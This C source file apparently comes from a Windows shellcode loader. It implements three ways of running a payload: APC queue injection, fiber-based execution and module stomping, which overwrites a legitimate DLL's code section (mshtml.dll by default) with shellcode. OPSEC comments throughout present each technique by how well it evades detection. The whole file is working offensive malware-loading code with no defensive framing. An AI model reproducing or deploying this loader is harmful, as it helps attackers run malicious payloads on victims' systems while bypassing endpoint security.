/*
 * execution_methods.c - All execution techniques
 */

#include "../include/execution.h"
#include "../include/utils.h"

// Fiber context structure
typedef struct _FIBER_CONTEXT {
    LPVOID shellcodeAddress;
    LPVOID originalFiber;
    BOOL executionComplete;
} FIBER_CONTEXT, *PFIBER_CONTEXT;

// Fiber callback
VOID CALLBACK ShellcodeFiberProc(LPVOID lpParameter) {
    PFIBER_CONTEXT ctx = (PFIBER_CONTEXT)lpParameter;

    ((void(*)())ctx->shellcodeAddress)();

    ctx->executionComplete = TRUE;
    SwitchToFiber(ctx->originalFiber);
}

LOADER_ERROR ExecuteShellcode(
    PSHELLCODE_CONTEXT ctx,
    EXECUTION_METHOD method,
    const char* stomp_dll
) {
    if (!ctx || !ctx->buffer || ctx->size == 0) {
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    switch (method) {
        case METHOD_APC:
            return Execute_APC(ctx->buffer, ctx->size);
        case METHOD_FIBER:
            return Execute_Fiber(ctx->buffer, ctx->size);
        case METHOD_MODULE_STOMP:
            return Execute_ModuleStomp(ctx->buffer, ctx->size, stomp_dll);
        default:
            return LOADER_ERROR_INVALID_PARAMETER;
    }
}

LOADER_ERROR PrepareExecutableMemory(
    unsigned char* shellcode,
    SIZE_T size,
    LPVOID* execMemory
) {
    LPVOID mem;
    DWORD oldProtect;

    // Allocate RW memory
    mem = VirtualAlloc(
        NULL,
        size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    if (!mem) {
        PrintError("VirtualAlloc", GetLastError());
        return LOADER_ERROR_ALLOCATION_FAILED;
    }

#ifdef DEBUG
    printf("[+] Allocated RW memory: 0x%p (%zu bytes)\n", mem, size);
#endif

    // Copy shellcode
    memcpy(mem, shellcode, size);
    PrintSuccess("Shellcode copied to allocated memory");

    // Change to RX (NEVER RWX)
    if (!VirtualProtect(mem, size, PAGE_EXECUTE_READ, &oldProtect)) {
        PrintError("VirtualProtect", GetLastError());
        SecureZeroMemory(mem, size);
        VirtualFree(mem, 0, MEM_RELEASE);
        return LOADER_ERROR_PROTECTION_FAILED;
    }

    PrintSuccess("Memory protection: RW -> RX");

    *execMemory = mem;
    return LOADER_SUCCESS;
}

void CleanupExecutableMemory(LPVOID execMemory, SIZE_T size) {
    if (execMemory) {
        DWORD oldProtect;
        // Make writable so we can zero it
        if (VirtualProtect(execMemory, size, PAGE_READWRITE, &oldProtect)) {
            SecureZeroMemory(execMemory, size);
        }
        VirtualFree(execMemory, 0, MEM_RELEASE);
        PrintSuccess("Executable memory cleaned up");
    }
}

LOADER_ERROR Execute_APC(unsigned char* shellcode, SIZE_T size) {
    LPVOID execMemory = NULL;
    HANDLE hThread = NULL;
    LOADER_ERROR result;

    PrintInfo("Execution Method: APC Queue");
    PrintInfo("OPSEC: Uses Windows APC mechanism");
#ifdef DEBUG
    printf("\n");
#endif

    // Prepare memory
    result = PrepareExecutableMemory(shellcode, size, &execMemory);
    if (result != LOADER_SUCCESS) {
        return result;
    }

    // Duplicate current thread handle
    if (!DuplicateHandle(
        GetCurrentProcess(),
        GetCurrentThread(),
        GetCurrentProcess(),
        &hThread,
        0,
        FALSE,
        DUPLICATE_SAME_ACCESS
    )) {
        PrintError("DuplicateHandle", GetLastError());
        SecureZeroMemory(execMemory, size);
        VirtualFree(execMemory, 0, MEM_RELEASE);
        return LOADER_ERROR_EXECUTION_FAILED;
    }

    PrintSuccess("Thread handle duplicated");

    // Queue APC
    if (!QueueUserAPC(
        (PAPCFUNC)execMemory,
        hThread,
        0
    )) {
        PrintError("QueueUserAPC", GetLastError());
        CloseHandle(hThread);
        SecureZeroMemory(execMemory, size);
        VirtualFree(execMemory, 0, MEM_RELEASE);
        return LOADER_ERROR_EXECUTION_FAILED;
    }

    PrintSuccess("APC queued to current thread");
    PrintInfo("Entering alertable wait state...");
#ifdef DEBUG
    printf("\n");
#endif

    // Enter alertable wait
    SleepEx(0, TRUE);

#ifdef DEBUG
    printf("\n");
#endif
    PrintSuccess("APC execution completed");

    // Cleanup
    CloseHandle(hThread);
    CleanupExecutableMemory(execMemory, size);

    return LOADER_SUCCESS;
}

LOADER_ERROR Execute_Fiber(unsigned char* shellcode, SIZE_T size) {
    LPVOID execMemory = NULL;
    LPVOID originalFiber = NULL;
    LPVOID shellcodeFiber = NULL;
    FIBER_CONTEXT fiberCtx = {0};
    LOADER_ERROR result;

    PrintInfo("Execution Method: Fiber-Based");
    PrintInfo("OPSEC: User-mode scheduling, rarely monitored");
#ifdef DEBUG
    printf("\n");
#endif

    // Prepare memory
    result = PrepareExecutableMemory(shellcode, size, &execMemory);
    if (result != LOADER_SUCCESS) {
        return result;
    }

    // Convert thread to fiber
    originalFiber = ConvertThreadToFiber(NULL);
    if (!originalFiber) {
        originalFiber = GetCurrentFiber();
        if (!originalFiber || originalFiber == (LPVOID)0x1E00) {
            PrintError("ConvertThreadToFiber", GetLastError());
            SecureZeroMemory(execMemory, size);
            VirtualFree(execMemory, 0, MEM_RELEASE);
            return LOADER_ERROR_EXECUTION_FAILED;
        }
    }

    PrintSuccess("Thread converted to fiber");

    // Setup fiber context
    fiberCtx.shellcodeAddress = execMemory;
    fiberCtx.originalFiber = originalFiber;
    fiberCtx.executionComplete = FALSE;

    // Create shellcode fiber
    shellcodeFiber = CreateFiber(
        0,
        ShellcodeFiberProc,
        &fiberCtx
    );

    if (!shellcodeFiber) {
        PrintError("CreateFiber", GetLastError());
        ConvertFiberToThread();
        SecureZeroMemory(execMemory, size);
        VirtualFree(execMemory, 0, MEM_RELEASE);
        return LOADER_ERROR_EXECUTION_FAILED;
    }

    PrintSuccess("Shellcode fiber created");
    PrintInfo("Switching to shellcode fiber...");
#ifdef DEBUG
    printf("\n");
#endif

    // Switch to fiber
    SwitchToFiber(shellcodeFiber);

#ifdef DEBUG
    printf("\n");
#endif
    PrintSuccess("Fiber execution completed");

    // Cleanup
    DeleteFiber(shellcodeFiber);
    ConvertFiberToThread();
    CleanupExecutableMemory(execMemory, size);

    return LOADER_SUCCESS;
}

LOADER_ERROR Execute_ModuleStomp(unsigned char* shellcode, SIZE_T size, const char* targetDll) {
    HMODULE hModule = NULL;
    PIMAGE_DOS_HEADER dosHeader;
    PIMAGE_NT_HEADERS ntHeaders;
    PIMAGE_SECTION_HEADER sectionHeader;
    LPVOID targetAddress = NULL;
    SIZE_T targetSize = 0;
    DWORD oldProtect;

    if (!targetDll || targetDll[0] == '\0') {
        targetDll = "mshtml.dll";
    }

    PrintInfo("Execution Method: Module Stomping");
    PrintInfo("OPSEC: Highest evasion - executes from legitimate DLL");
    PrintWarning("Target DLL will be permanently modified in memory");
#ifdef DEBUG
    printf("\n");
#endif

    // Load target DLL
    hModule = LoadLibraryA(targetDll);
    if (!hModule) {
        PrintError("LoadLibraryA", GetLastError());
        return LOADER_ERROR_EXECUTION_FAILED;
    }

#ifdef DEBUG
    printf("[+] Loaded target module: %s @ 0x%p\n", targetDll, hModule);
#endif

    // Parse PE headers
    dosHeader = (PIMAGE_DOS_HEADER)hModule;
    ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dosHeader->e_lfanew);
    sectionHeader = IMAGE_FIRST_SECTION(ntHeaders);

    // Find executable section
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (sectionHeader->Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            targetAddress = (LPVOID)((BYTE*)hModule + sectionHeader->VirtualAddress);
            targetSize = sectionHeader->Misc.VirtualSize;

#ifdef DEBUG
            printf("[+] Found executable section: %.8s\n", sectionHeader->Name);
            printf("    Address: 0x%p\n", targetAddress);
            printf("    Size: %zu bytes\n", targetSize);
#endif
            break;
        }
        sectionHeader++;
    }

    if (!targetAddress || targetSize < size) {
#ifdef DEBUG
        printf("[-] No suitable section found (need %zu bytes)\n", size);
#endif
        FreeLibrary(hModule);
        return LOADER_ERROR_EXECUTION_FAILED;
    }

    // Change protection to RW
    if (!VirtualProtect(targetAddress, size, PAGE_READWRITE, &oldProtect)) {
        PrintError("VirtualProtect (RW)", GetLastError());
        FreeLibrary(hModule);
        return LOADER_ERROR_PROTECTION_FAILED;
    }

    PrintSuccess("Section protection: RX -> RW");

    // Overwrite with shellcode
    memcpy(targetAddress, shellcode, size);
    PrintSuccess("Shellcode written to module section");

    // Restore RX protection
    DWORD temp;
    if (!VirtualProtect(targetAddress, size, PAGE_EXECUTE_READ, &temp)) {
        PrintError("VirtualProtect (RX)", GetLastError());
        FreeLibrary(hModule);
        return LOADER_ERROR_PROTECTION_FAILED;
    }

    PrintSuccess("Section protection: RW -> RX");
#ifdef DEBUG
    printf("[*] Executing from %s!.text section...\n", targetDll);
    printf("\n");
#endif

    // Execute
    ((void(*)())targetAddress)();

#ifdef DEBUG
    printf("\n");
#endif
    PrintSuccess("Module stomp execution completed");
    PrintWarning("DLL left loaded with modified section");

    return LOADER_SUCCESS;
}
